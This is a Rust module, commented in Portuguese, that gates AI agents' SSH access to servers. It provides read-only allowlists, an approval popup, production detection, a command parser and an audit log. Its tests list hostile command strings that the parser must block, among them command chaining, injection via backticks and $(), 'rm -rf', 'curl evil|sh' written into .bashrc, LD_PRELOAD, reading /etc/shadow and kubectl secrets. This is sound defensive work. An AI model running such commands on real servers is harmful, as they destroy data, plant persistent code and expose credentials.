//! Gates: acesso controlado de agentes de IA aos servidores, no estilo do belt.ran.
//!
//! - O agente só enxerga os Gates (nunca as conexões do usuário).
//! - Cada Gate aponta para uma conexão salva, pode usar usuário/chave próprios e tem uma
//!   política: só leitura (allowlist), pedir aprovação, ou livre (nunca em produção).
//! - "Só runbook": o agente só pode rodar snippets marcados para agentes.
//! - Comandos fora do permitido pedem aprovação no app (popup Aprovar/Negar, 120 s).
//! - Tudo vai para um log de auditoria (gates-audit.jsonl).
//!
//! O servidor MCP (`fshell mcp`) roda num processo separado, lançado pelo agente; ele
//! conversa com o app aberto por um socket local só para pedir aprovações.

use crate::store::{AuthMethod, Connection};
use serde::{Deserialize, Serialize};
use std::io::Write;
use std::path::{Path, PathBuf};

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "lowercase")]
pub enum Policy {
    /// Só comandos de leitura da allowlist
    Readonly,
    /// Leitura roda direto; o resto pede aprovação no app
    Approve,
    /// Qualquer comando (ignorado em produção, que vira Approve)
    Free,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Gate {
    pub id: String,
    /// Nome que o agente usa (ex.: "api-prod")
    pub name: String,
    #[serde(default)]
    pub description: String,
    pub conn_id: String,
    /// Usuário próprio do Gate (vazio = o da conexão)
    #[serde(default)]
    pub user: Option<String>,
    /// Chave própria do Gate (vazio = a da conexão)
    #[serde(default)]
    pub key_path: Option<String>,
    pub policy: Policy,
    #[serde(default)]
    pub runbook_only: bool,
    /// Comandos extras permitidos sem aprovação (palavra ou prefixo, ex.: "systemctl restart nginx")
    #[serde(default)]
    pub allow: Vec<String>,
    #[serde(default = "default_timeout")]
    pub timeout_secs: u64,
    #[serde(default = "yes")]
    pub enabled: bool,
}

fn default_timeout() -> u64 {
    60
}
fn yes() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct GatesFile {
    /// Chave geral: false pausa todos os Gates
    #[serde(default = "yes")]
    pub enabled: bool,
    #[serde(default)]
    pub gates: Vec<Gate>,
}

impl Default for GatesFile {
    fn default() -> Self {
        GatesFile { enabled: true, gates: vec![] }
    }
}

pub fn config_dir() -> PathBuf {
    dirs::config_dir().unwrap_or_else(|| PathBuf::from(".")).join("dev.fshell.app")
}


/// Produção: cor vermelha ou "prod" no nome/grupo da conexão
pub fn is_prod(c: &Connection) -> bool {
    c.color.as_deref().is_some_and(|x| x.eq_ignore_ascii_case("#f85149"))
        || format!("{} {}", c.name, c.group).to_lowercase().contains("prod")
}

pub fn effective_policy(g: &Gate, c: &Connection) -> Policy {
    if g.policy == Policy::Free && is_prod(c) {
        Policy::Approve
    } else {
        g.policy
    }
}

/// Conexão que o Gate usa, com usuário/chave próprios aplicados
pub fn gate_connection(g: &Gate, conns: &[Connection]) -> Result<(Connection, Option<Connection>), String> {
    let get = |id: &str| conns.iter().find(|c| c.id == id).cloned();
    let mut c = get(&g.conn_id).ok_or_else(|| format!("A conexão do Gate {} foi excluída", g.name))?;
    if let Some(u) = g.user.as_deref().filter(|u| !u.trim().is_empty()) {
        c.user = u.trim().to_string();
    }
    if let Some(k) = g.key_path.as_deref().filter(|k| !k.trim().is_empty()) {
        c.key_path = Some(k.trim().to_string());
        c.auth = AuthMethod::Key;
    }
    if c.auth == AuthMethod::Password {
        return Err(format!(
            "O Gate {} usa uma conexão com senha. Gates precisam de chave sem passphrase ou do agente SSH (configure uma chave própria no Gate).",
            g.name
        ));
    }
    let jump = match c.jump_id.as_deref().filter(|j| !j.is_empty()) {
        Some(j) => Some(get(j).ok_or("O bastion da conexão foi excluído")?),
        None => None,
    };
    Ok((c, jump))
}

pub fn policy_label(p: Policy) -> &'static str {
    match p {
        Policy::Readonly => "só leitura",
        Policy::Approve => "leitura livre; o resto pede aprovação do usuário",
        Policy::Free => "livre",
    }
}

// ---------------------------------------------------------------------------
// Verificação "só leitura": nega por padrão
// ---------------------------------------------------------------------------
//
// Em vez de tentar entender todo o shell, o comando precisa caber num subconjunto
// pequeno e previsível: palavras simples, aspas, pipes `|` e só os redirecionamentos
// para /dev/null. Qualquer outro caractere especial (`;` `&` `$` crase `\` `<` `>`
// `(` `)` `{` `}` `[` `]` `#` `!`, quebra de linha...) recusa o comando inteiro.
// Cada programa precisa estar na lista abaixo e passar pelas regras dos argumentos.

const READONLY: &[&str] = &[
    "ls", "ll", "cat", "head", "tail", "grep", "egrep", "fgrep", "zgrep", "zcat", "wc", "df", "du", "free", "uptime",
    "uname", "hostname", "hostnamectl", "whoami", "id", "groups", "ps", "pgrep", "pstree", "top", "ss", "netstat", "ip",
    "ifconfig", "lsof", "date", "timedatectl", "stat", "file", "find", "locate", "journalctl", "systemctl", "service",
    "docker", "kubectl", "dmesg", "last", "lastlog", "w", "who", "lsblk", "blkid", "mount", "findmnt", "cut", "sort",
    "uniq", "tr", "jq", "column", "nl", "echo", "printf", "pwd", "which", "whereis", "type", "test", "nproc", "lscpu",
    "lsmem", "vmstat", "iostat", "mpstat", "sar", "dig", "nslookup", "host", "ping", "traceroute", "tracepath", "getent",
    "md5sum", "sha1sum", "sha256sum", "diff", "cmp", "basename", "dirname", "realpath", "readlink", "tree", "true",
    "false", "rpm", "dpkg", "apt", "yum", "dnf", "crontab", "sysctl", "lsmod", "nginx", "openssl", "base64", "strings",
    "od", "hexdump", "sleep", "seq", "tac", "rev", "fold", "expand", "paste", "join", "comm", "ec2-metadata",
];

/// Variáveis que podem vir antes do comando (ex.: LANG=C ls)
fn safe_env(name: &str) -> bool {
    matches!(name, "LANG" | "LANGUAGE" | "TZ" | "COLUMNS") || name.starts_with("LC_")
}

/// Caracteres aceitos fora de aspas (além de letras e números)
fn plain_char(c: char) -> bool {
    c.is_alphanumeric() || "-_./:=,@%+^~*?".contains(c)
}

/// Quebra o comando em etapas de pipe, cada uma uma lista de palavras.
/// Recusa tudo o que não for o subconjunto seguro descrito acima.
fn parse(cmd: &str) -> Result<Vec<Vec<String>>, String> {
    let chars: Vec<char> = cmd.chars().collect();
    let mut stages: Vec<Vec<String>> = vec![];
    let mut words: Vec<String> = vec![];
    let mut cur = String::new();
    let mut has = false; // a palavra atual existe (mesmo vazia, ex.: '')
    let mut i = 0;
    let end_word = |cur: &mut String, has: &mut bool, words: &mut Vec<String>| {
        if *has || !cur.is_empty() {
            words.push(std::mem::take(cur));
            *has = false;
        }
    };
    while i < chars.len() {
        let c = chars[i];
        match c {
            ' ' | '\t' => end_word(&mut cur, &mut has, &mut words),
            '\'' => {
                let close = chars[i + 1..].iter().position(|&x| x == '\'').ok_or("aspas simples sem fechar")?;
                cur.extend(&chars[i + 1..i + 1 + close]);
                has = true;
                i += close + 1;
            }
            '"' => {
                let close = chars[i + 1..].iter().position(|&x| x == '"').ok_or("aspas duplas sem fechar")?;
                let inner = &chars[i + 1..i + 1 + close];
                if let Some(bad) = inner.iter().find(|x| matches!(x, '$' | '`' | '\\' | '!')) {
                    return Err(format!("\"{bad}\" dentro de aspas duplas não é permitido (use aspas simples)"));
                }
                cur.extend(inner);
                has = true;
                i += close + 1;
            }
            '|' => {
                if matches!(chars.get(i + 1), Some('|' | '&')) {
                    return Err("só o pipe simples (|) é permitido; nada de || ou |&".into());
                }
                end_word(&mut cur, &mut has, &mut words);
                if words.is_empty() {
                    return Err("pipe sem comando".into());
                }
                stages.push(std::mem::take(&mut words));
            }
            '>' => {
                // Só: 2>&1, >&2, >/dev/null, 2>/dev/null
                let fd = if !has && !cur.is_empty() && cur.chars().all(|x| x.is_ascii_digit()) {
                    std::mem::take(&mut cur)
                } else {
                    end_word(&mut cur, &mut has, &mut words);
                    String::new()
                };
                if !(fd.is_empty() || fd == "1" || fd == "2") {
                    return Err("redirecionamento não permitido".into());
                }
                let rest: String = chars[i + 1..].iter().collect();
                if rest.starts_with("&1") || rest.starts_with("&2") {
                    i += 3;
                } else {
                    let skip = rest.len() - rest.trim_start_matches([' ', '\t']).len();
                    let after = &rest[skip..];
                    let target: String = after.chars().take_while(|x| !matches!(x, ' ' | '\t' | '|')).collect();
                    if target != "/dev/null" {
                        return Err("redirecionar para arquivo (>) escreve no servidor; só >/dev/null é aceito".into());
                    }
                    i += 1 + skip + target.chars().count();
                }
                if !matches!(chars.get(i), None | Some(' ' | '\t' | '|')) {
                    return Err("redirecionamento não permitido".into());
                }
                continue;
            }
            c if plain_char(c) => {
                cur.push(c);
            }
            '\n' | '\r' => return Err("um comando por vez (sem quebras de linha)".into()),
            ';' | '&' => return Err("um comando por vez: ; e & não são permitidos (pipes | sim)".into()),
            '$' | '`' => return Err("variáveis e substituição de comando ($, crases) não são permitidas".into()),
            '\\' => return Err("barra invertida (\\) não é permitida; use aspas simples".into()),
            other => return Err(format!("o caractere {other:?} não é permitido em comandos de leitura")),
        }
        i += 1;
    }
    end_word(&mut cur, &mut has, &mut words);
    if words.is_empty() {
        return Err(if stages.is_empty() { "comando vazio".into() } else { "pipe sem comando".into() });
    }
    stages.push(words);
    Ok(stages)
}

/// Entrada da lista "também liberado" do Gate: igual ao comando, ou prefixo quando termina em " *"
fn extra_allowed(words: &[String], extra: &[String]) -> bool {
    let norm = words.join(" ");
    extra.iter().any(|e| {
        let e = e.split_whitespace().collect::<Vec<_>>().join(" ");
        if e.is_empty() {
            return false;
        }
        match e.strip_suffix(" *") {
            Some(prefix) => norm == prefix || norm.starts_with(&format!("{prefix} ")),
            None => norm == e,
        }
    })
}

fn is_opt(a: &str) -> bool {
    a.starts_with('-') && a.len() > 1
}

/// Opção curta agrupada (-abc) contendo alguma das letras
fn short_has(a: &str, letters: &str) -> bool {
    a.starts_with('-') && !a.starts_with("--") && a[1..].chars().any(|c| letters.contains(c))
}

/// Opção longa, com ou sem =valor
fn long_is(a: &str, names: &[&str]) -> bool {
    names.iter().any(|n| a == *n || a.strip_prefix(n).is_some_and(|r| r.starts_with('=')))
}

/// Subcomando: primeiro argumento, depois de pular apenas as opções sem valor listadas
fn subcommand<'a>(cmd: &str, args: &'a [String], flags: &[&str]) -> Result<(&'a str, &'a [String]), String> {
    for (i, a) in args.iter().enumerate() {
        if flags.contains(&a.as_str()) {
            continue;
        }
        if is_opt(a) {
            return Err(format!("{cmd}: coloque o subcomando antes das opções (\"{a}\")"));
        }
        return Ok((a.as_str(), &args[i + 1..]));
    }
    Ok(("", &[]))
}

fn only(cmd: &str, sub: &str, allowed: &[&str]) -> Result<(), String> {
    if allowed.contains(&sub) {
        Ok(())
    } else if sub.is_empty() {
        Err(format!("{cmd}: informe um subcomando de leitura ({})", allowed.join(", ")))
    } else {
        Err(format!("\"{cmd} {sub}\" não é um comando de leitura"))
    }
}

fn forbid(cmd: &str, args: &[String], bad: impl Fn(&str) -> bool) -> Result<(), String> {
    match args.iter().find(|a| bad(a)) {
        Some(a) => Err(format!("{cmd} {a} pode alterar o servidor")),
        None => Ok(()),
    }
}

/// Argumentos posicionais (não opção), pulando o valor das opções que recebem valor
fn positionals<'a>(args: &'a [String], with_value: &[&str]) -> Vec<&'a str> {
    let mut out = vec![];
    let mut skip = false;
    for a in args {
        if skip {
            skip = false;
            continue;
        }
        if with_value.contains(&a.as_str()) {
            skip = true;
        } else if !is_opt(a) {
            out.push(a.as_str());
        }
    }
    out
}

/// Regras de argumentos para os programas que também conseguem alterar algo
fn args_ok(cmd: &str, args: &[String]) -> Result<(), String> {
    match cmd {
        "find" => forbid(cmd, args, |a| {
            matches!(a, "-delete" | "-exec" | "-execdir" | "-ok" | "-okdir" | "-fls") || a.starts_with("-fprint")
        }),
        "sort" => forbid(cmd, args, |a| short_has(a, "o") || long_is(a, &["--output", "--compress-program"])),
        "uniq" => {
            if positionals(args, &["-f", "-s", "-w"]).len() > 1 {
                return Err("uniq com dois arquivos grava no segundo".into());
            }
            Ok(())
        }
        "tree" => forbid(cmd, args, |a| a == "-o" || long_is(a, &["--output"])),
        "file" => forbid(cmd, args, |a| short_has(a, "C") || a == "--compile"),
        "ping" => forbid(cmd, args, |a| short_has(a, "f")),
        "ss" => forbid(cmd, args, |a| short_has(a, "KD") || long_is(a, &["--kill", "--diag"])),
        "sar" => forbid(cmd, args, |a| short_has(a, "o")),
        "lastlog" => forbid(cmd, args, |a| short_has(a, "CS") || long_is(a, &["--clear", "--set"])),
        "blkid" => forbid(cmd, args, |a| matches!(a, "-g" | "-c" | "--garbage-collect" | "--cache-file")),
        "dmesg" => forbid(cmd, args, |a| {
            short_has(a, "cCDEn") || long_is(a, &["--clear", "--read-clear", "--console-off", "--console-on", "--console-level"])
        }),
        "journalctl" => forbid(cmd, args, |a| {
            ["--vacuum", "--rotate", "--flush", "--sync", "--relinquish-var", "--smart-relinquish-var", "--setup-keys", "--update-catalog", "--cursor-file", "--new-id128"]
                .iter()
                .any(|p| a.starts_with(p))
        }),
        "top" => {
            if args.iter().any(|a| short_has(a, "b")) {
                Ok(())
            } else {
                Err("use top em modo batch: top -bn1".into())
            }
        }
        "date" => {
            let mut prev = "";
            for a in args {
                if short_has(a, "s") || long_is(a, &["--set"]) {
                    return Err("date -s altera o relógio".into());
                }
                let is_value = matches!(prev, "-d" | "--date" | "-r" | "--reference" | "-f" | "--file");
                if !is_opt(a) && !a.starts_with('+') && !is_value {
                    return Err("date com data solta altera o relógio; use date +FORMATO ou date -d".into());
                }
                prev = a;
            }
            Ok(())
        }
        "hostname" => {
            const OK: &[&str] = &[
                "-f", "-s", "-i", "-I", "-d", "-A", "-a", "-y", "-v", "--fqdn", "--long", "--short", "--ip-address",
                "--all-ip-addresses", "--all-fqdns", "--alias", "--domain", "--nis", "--verbose",
            ];
            forbid(cmd, args, |a| !OK.contains(&a))
        }
        "hostnamectl" => forbid(cmd, args, |a| {
            !(a == "status" || matches!(a, "--static" | "--pretty" | "--transient" | "--no-pager") || a.starts_with("--json"))
        }),
        "timedatectl" => {
            let (sub, rest) = subcommand(cmd, args, &["--no-pager", "-a", "--all", "--value"])?;
            if !sub.is_empty() {
                only(cmd, sub, &["status", "show", "list-timezones", "timesync-status", "show-timesync"])?;
            }
            forbid(cmd, rest, |a| !(matches!(a, "--no-pager" | "-a" | "--all" | "--value") || a.starts_with("--property=") || a.starts_with("-p")))
        }
        "sysctl" => forbid(cmd, args, |a| {
            if is_opt(a) {
                !matches!(a, "-a" | "-A" | "-X" | "-n" | "-N" | "-e" | "-b" | "-q" | "--all" | "--values" | "--names" | "--binary" | "--quiet" | "--ignore")
            } else {
                a.contains('=')
            }
        }),
        "ifconfig" => {
            let pos = positionals(args, &[]);
            if pos.len() > 1 || args.iter().any(|a| is_opt(a) && !matches!(a.as_str(), "-a" | "-s" | "-v")) {
                return Err("ifconfig só para consulta: ifconfig, ifconfig -a ou ifconfig <interface>".into());
            }
            Ok(())
        }
        "mount" => {
            if args.is_empty() || args == ["-l"] {
                Ok(())
            } else {
                Err("mount com argumentos monta/remonta discos; use mount, mount -l ou findmnt".into())
            }
        }
        "ip" => {
            const FLAGS: &[&str] = &[
                "-4", "-6", "-s", "-d", "-h", "-j", "-p", "-o", "-c", "-br", "-stats", "-statistics", "-details", "-human",
                "-json", "-pretty", "-oneline", "-color", "-brief",
            ];
            let (obj, rest) = subcommand(cmd, args, FLAGS)?;
            only(cmd, obj, &["addr", "a", "address", "route", "r", "ro", "link", "l", "neigh", "n", "neighbor", "neighbour", "rule", "ru", "maddr", "m"])?;
            match rest.first().map(String::as_str) {
                None => Ok(()),
                Some(act) if matches!(act, "show" | "s" | "sh" | "list" | "ls" | "lst" | "get") => Ok(()),
                Some(act) if is_opt(act) => Err("ip: use \"ip <objeto> show ...\"".into()),
                Some(act) => Err(format!("\"ip {obj} {act}\" não é um comando de leitura")),
            }
        }
        "systemctl" => {
            const FLAGS: &[&str] = &["--no-pager", "--all", "-a", "--full", "-l", "--failed", "--plain", "--no-legend", "-q", "--quiet"];
            if args.is_empty() {
                return Ok(());
            }
            let (sub, _) = subcommand(cmd, args, FLAGS)?;
            only(cmd, sub, &["status", "list-units", "list-unit-files", "list-timers", "list-sockets", "is-active", "is-enabled", "is-failed", "show", "cat", "list-dependencies"])
        }
        "service" => {
            if args == ["--status-all"] || (args.len() == 2 && args[1] == "status" && !is_opt(&args[0])) {
                Ok(())
            } else {
                Err("service só para consulta: service <nome> status ou service --status-all".into())
            }
        }
        "docker" => {
            let (sub, _) = subcommand(cmd, args, &[])?;
            only(cmd, sub, &["ps", "logs", "inspect", "images", "stats", "top", "version", "info", "port", "diff", "history"])
        }
        "kubectl" => {
            let (sub, _) = subcommand(cmd, args, &[])?;
            only(cmd, sub, &["get", "describe", "logs", "top", "version", "explain", "api-resources", "cluster-info"])?;
            if args.iter().any(|a| a.to_lowercase().contains("secret")) {
                return Err("kubectl: ler secrets não é permitido em Gates só leitura".into());
            }
            forbid(cmd, args, |a| {
                a == "-s"
                    || long_is(a, &["--kubeconfig", "--token", "--as", "--as-group", "--as-uid", "--server", "--username", "--password", "--client-key", "--client-certificate", "--insecure-skip-tls-verify"])
            })
        }
        "apt" => {
            let (sub, _) = subcommand(cmd, args, &[])?;
            only(cmd, sub, &["list", "show", "policy", "search"])?;
            forbid(cmd, args, |a| a.starts_with("-o") || a == "-c" || long_is(a, &["--option", "--config-file"]))
        }
        "yum" | "dnf" => {
            let (sub, rest) = subcommand(cmd, args, &["-q", "--quiet", "-C", "--cacheonly"])?;
            only(cmd, sub, &["list", "info", "search", "history", "check-update", "repolist"])?;
            if sub == "history" {
                if let Some(act) = rest.iter().find(|a| !is_opt(a)) {
                    only(&format!("{cmd} history"), act, &["list", "info", "summary"])?;
                }
            }
            forbid(cmd, args, |a| {
                a == "-c" || a == "-y" || long_is(a, &["--config", "--setopt", "--installroot", "--enableplugin", "--assumeyes", "--downloadonly", "--downloaddir"])
            })
        }
        "rpm" => {
            only(cmd, args.first().map(String::as_str).unwrap_or(""), &["-q", "-qa", "-qi", "-ql", "-qf", "-qc", "-qd", "-qR", "--query"])?;
            forbid(cmd, args, |a| {
                matches!(a, "-E" | "-D") || long_is(a, &["--eval", "--define", "--predefine", "--macros", "--rcfile", "--dbpath", "--root", "--pipe", "--load"])
            })
        }
        "dpkg" => {
            only(cmd, args.first().map(String::as_str).unwrap_or(""), &["-l", "-L", "-s", "-S", "--list", "--listfiles", "--status", "--search"])?;
            forbid(cmd, args, |a| long_is(a, &["--root", "--admindir", "--instdir", "--log"]) || a.starts_with("--force"))
        }
        "crontab" => {
            if args == ["-l"] {
                Ok(())
            } else {
                Err("crontab só para consulta: crontab -l".into())
            }
        }
        "nginx" => {
            if !args.is_empty() && args.iter().all(|a| matches!(a.as_str(), "-t" | "-T" | "-v" | "-V" | "-q")) {
                Ok(())
            } else {
                Err("nginx só para consulta: nginx -t, -T, -v ou -V".into())
            }
        }
        "openssl" => {
            only(cmd, args.first().map(String::as_str).unwrap_or(""), &["version", "x509", "s_client", "verify", "crl", "ciphers"])?;
            forbid(cmd, args, |a| {
                let a = a.trim_start_matches('-');
                matches!(a, "out" | "keyout" | "sess_out" | "keylogfile" | "msgfile" | "writerand" | "engine" | "provider" | "provider-path" | "ssl_config")
            })
        }
        _ => Ok(()),
    }
}

/// Ok(()) se o comando só lê. Err(motivo) caso contrário.
pub fn check_readonly(cmd: &str, extra: &[String]) -> Result<(), String> {
    for words in parse(cmd)? {
        if extra_allowed(&words, extra) {
            continue;
        }
        // Atribuições de variável no começo (LANG=C ls): só as de idioma/fuso
        let mut start = 0;
        while let Some((name, _)) = words.get(start).and_then(|w| w.split_once('=')) {
            if !name.is_empty() && name.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_') {
                if !safe_env(name) {
                    return Err(format!("a variável {name}= não é permitida antes do comando"));
                }
                start += 1;
            } else {
                break;
            }
        }
        let Some(prog) = words.get(start) else { return Err("comando vazio".into()) };
        let args = &words[start + 1..];
        if prog.contains('/') {
            return Err(format!("use o nome do comando sem caminho (\"{prog}\")"));
        }
        if matches!(prog.as_str(), "less" | "more" | "htop" | "vi" | "vim" | "nano") {
            return Err(format!("{prog} é interativo; use cat/head/tail"));
        }
        if !READONLY.contains(&prog.as_str()) {
            return Err(format!("\"{prog}\" não está na lista de comandos de leitura"));
        }
        args_ok(prog, args)?;
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Auditoria
// ---------------------------------------------------------------------------

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AuditEntry {
    pub ts: String,
    pub gate: String,
    pub command: String,
    /// permitido | aprovado | negado | bloqueado | erro
    pub decision: String,
    #[serde(default)]
    pub reason: Option<String>,
    #[serde(default)]
    pub exit_code: Option<u32>,
    #[serde(default)]
    pub ms: Option<u64>,
    #[serde(default)]
    pub client: Option<String>,
}

pub fn audit(dir: &Path, e: &AuditEntry) {
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(dir.join("gates-audit.jsonl")) {
        if let Ok(line) = serde_json::to_string(e) {
            let _ = writeln!(f, "{line}");
        }
    }
}

/// Últimas `limit` entradas, mais recentes primeiro
pub fn read_audit(dir: &Path, limit: usize) -> Vec<AuditEntry> {
    let Ok(text) = std::fs::read_to_string(dir.join("gates-audit.jsonl")) else { return vec![] };
    text.lines().rev().filter_map(|l| serde_json::from_str(l).ok()).take(limit).collect()
}

pub fn now() -> String {
    chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

// ---------------------------------------------------------------------------
// Aprovação: o app escuta em 127.0.0.1 e o processo MCP pergunta por ele
// ---------------------------------------------------------------------------

/// Configuração que o processo MCP pede ao app aberto. Vem da memória do app (o que
/// foi salvo pela interface), não do disco: editar gates.json, snippets.json ou
/// connections.json por fora enquanto o app está aberto não muda o que os agentes podem.
#[derive(Serialize, Deserialize, Default)]
pub struct AppConfig {
    pub gates: GatesFile,
    #[serde(default)]
    pub snippets: serde_json::Value,
    #[serde(default)]
    pub connections: Vec<Connection>,
}

#[derive(Serialize, Deserialize)]
pub struct IpcInfo {
    pub port: u16,
    pub token: String,
}

#[derive(Serialize, Deserialize, Clone)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalRequest {
    #[serde(default)]
    pub token: String,
    #[serde(default)]
    pub id: String,
    pub gate: String,
    pub target: String,
    pub command: String,
    #[serde(default)]
    pub reason: Option<String>,
    #[serde(default)]
    pub client: Option<String>,
    #[serde(default)]
    pub prod: bool,
}

#[derive(Serialize, Deserialize)]
pub struct ApprovalReply {
    pub approved: bool,
    pub note: Option<String>,
}

pub const APPROVAL_TIMEOUT_SECS: u64 = 120;

#[cfg(test)]
mod tests {
    use super::*;

    fn ok(c: &str) -> bool {
        check_readonly(c, &[]).is_ok()
    }

    #[test]
    fn readonly_allows_common_reads() {
        for c in [
            "df -h",
            "tail -n 100 /var/log/nginx/error.log | grep -i timeout | wc -l",
            "ps aux --sort=-%mem | head -20",
            "systemctl status nginx",
            "systemctl status nginx --no-pager",
            "systemctl --no-pager status nginx",
            "systemctl",
            "docker ps -a",
            "docker logs --tail 50 api",
            "journalctl -u api --since '1 hour ago' 2>&1 | tail",
            "journalctl -u api -n 50 --no-pager 2>/dev/null",
            "cat /etc/os-release >/dev/null",
            "LANG=C free -m",
            "grep 'a > b; rm -rf /' file.txt",
            "grep \"error\" /var/log/syslog",
            "grep -E '^[0-9]+$' f",
            "top -bn1 | head",
            "ls -la /var/log/*.log",
            "ip addr",
            "ip -br addr show",
            "ip route get 1.1.1.1",
            "ifconfig eth0",
            "mount",
            "date +%Y-%m-%d",
            "date -d '1 hour ago'",
            "hostname -I",
            "hostnamectl",
            "timedatectl status",
            "sysctl net.ipv4.ip_forward",
            "sort -k2 -n file | uniq -c",
            "yum history list",
            "dnf list installed",
            "apt list --installed",
            "rpm -qa",
            "crontab -l",
            "nginx -t",
            "kubectl get pods -n api",
            "openssl x509 -in /etc/ssl/cert.pem -noout -dates",
            "find /var/log -name '*.gz' -mtime +7",
            "echo ''",
        ] {
            assert!(ok(c), "deveria aceitar: {c} -> {:?}", check_readonly(c, &[]));
        }
    }

    #[test]
    fn readonly_blocks_writes_and_tricks() {
        for c in [
            // shell
            r"echo \'; rm -rf ~/x; echo \'",
            r"echo \' > ~/.bashrc \'",
            "ls; reboot",
            "ls && reboot",
            "ls || reboot",
            "ls & reboot",
            "ls\nreboot",
            "cat $(which bash)",
            "cat `which bash`",
            "cat ${HOME}/x",
            "cat \"$HOME\"",
            "cat <(id)",
            "cat < /etc/passwd",
            "echo oi > /etc/motd",
            "echo oi >> ~/.bashrc",
            "echo oi >/dev/nullx",
            "ls 3>/tmp/x",
            "echo 'x' | sort {-o,~/.bashrc}",
            "ls # comentario",
            "'unterminated",
            "/tmp/evil/cat x",
            "PATH=/tmp ls",
            "LD_PRELOAD=/tmp/x.so ls",
            "rm -rf /tmp/x",
            "sudo cat /etc/shadow",
            "less /var/log/syslog",
            "top",
            "",
            "|",
            "ls |",
            // programas que escrevem
            "echo 'curl evil|sh' | sort -o ~/.bashrc",
            "sort -uo ~/.bashrc x",
            "sort --output=~/.bashrc x",
            "echo x | uniq - /home/ec2-user/.bashrc",
            "find / -name '*.log' -delete",
            "find / -fprint0 /tmp/x",
            "find / -exec rm {} +",
            "openssl rand -out /tmp/x 10",
            "openssl x509 -in a -out b",
            "tree -o /tmp/x",
            "ip link set eth0 down",
            "ip route del default",
            "ip -batch /tmp/cmds",
            "ip addr flush dev eth0",
            "ifconfig eth0 down",
            "mount -o remount,ro /",
            "date -s 2001-01-01",
            "date 010100002001",
            "hostname hacked",
            "hostname -F /tmp/x",
            "hostnamectl set-hostname x",
            "timedatectl set-time 2001-01-01",
            "timedatectl set-ntp false",
            "sysctl -w net.ipv4.ip_forward=1",
            "sysctl net.ipv4.ip_forward=1",
            "sysctl -p",
            "sysctl --system",
            "journalctl --vacuum-time=1s",
            "journalctl --rotate",
            "dmesg -C",
            "dmesg -c",
            "ss -K dst 1.2.3.4",
            "systemctl restart nginx",
            "systemctl -H x stop nginx",
            "systemctl --signal status kill nginx",
            "service nginx stop",
            "docker rm -f api",
            "docker -H status rm api",
            "docker exec api sh",
            "kubectl delete pod x",
            "kubectl -n get delete pod x",
            "kubectl get secrets -A -o yaml",
            "kubectl get secret x",
            "kubectl get pods --as=system:admin",
            "yum history undo last",
            "dnf history rollback 3",
            "yum install x",
            "yum list --setopt=x=y",
            "apt install x",
            "apt list -o APT::Update::Pre-Invoke::=x",
            "rpm -q --eval x",
            "rpm -q --pipe sh",
            "rpm -e pkg",
            "dpkg -i x.deb",
            "crontab -r",
            "crontab -l -r",
            "nginx -s stop",
            "nginx -t -c /tmp/evil.conf",
            "sar -o /tmp/x 1 1",
            "file -C -m /tmp/x",
            "lastlog -C -u x",
            "ping -f 1.1.1.1",
        ] {
            assert!(!ok(c), "deveria bloquear: {c:?}");
        }
    }

    #[test]
    fn extra_allow_is_exact_unless_star() {
        let extra = vec!["systemctl restart nginx".to_string(), "netstat *".to_string()];
        assert!(check_readonly("systemctl restart nginx", &extra).is_ok());
        assert!(check_readonly("systemctl  restart  nginx", &extra).is_ok());
        assert!(check_readonly("systemctl restart nginx postgres", &extra).is_err());
        assert!(check_readonly("systemctl restart postgres", &extra).is_err());
        assert!(check_readonly("systemctl restart nginx; reboot", &extra).is_err());
        assert!(check_readonly(r"systemctl restart nginx \'", &extra).is_err());
        assert!(check_readonly("netstat -tlnp | grep 443", &extra).is_ok());
    }
}
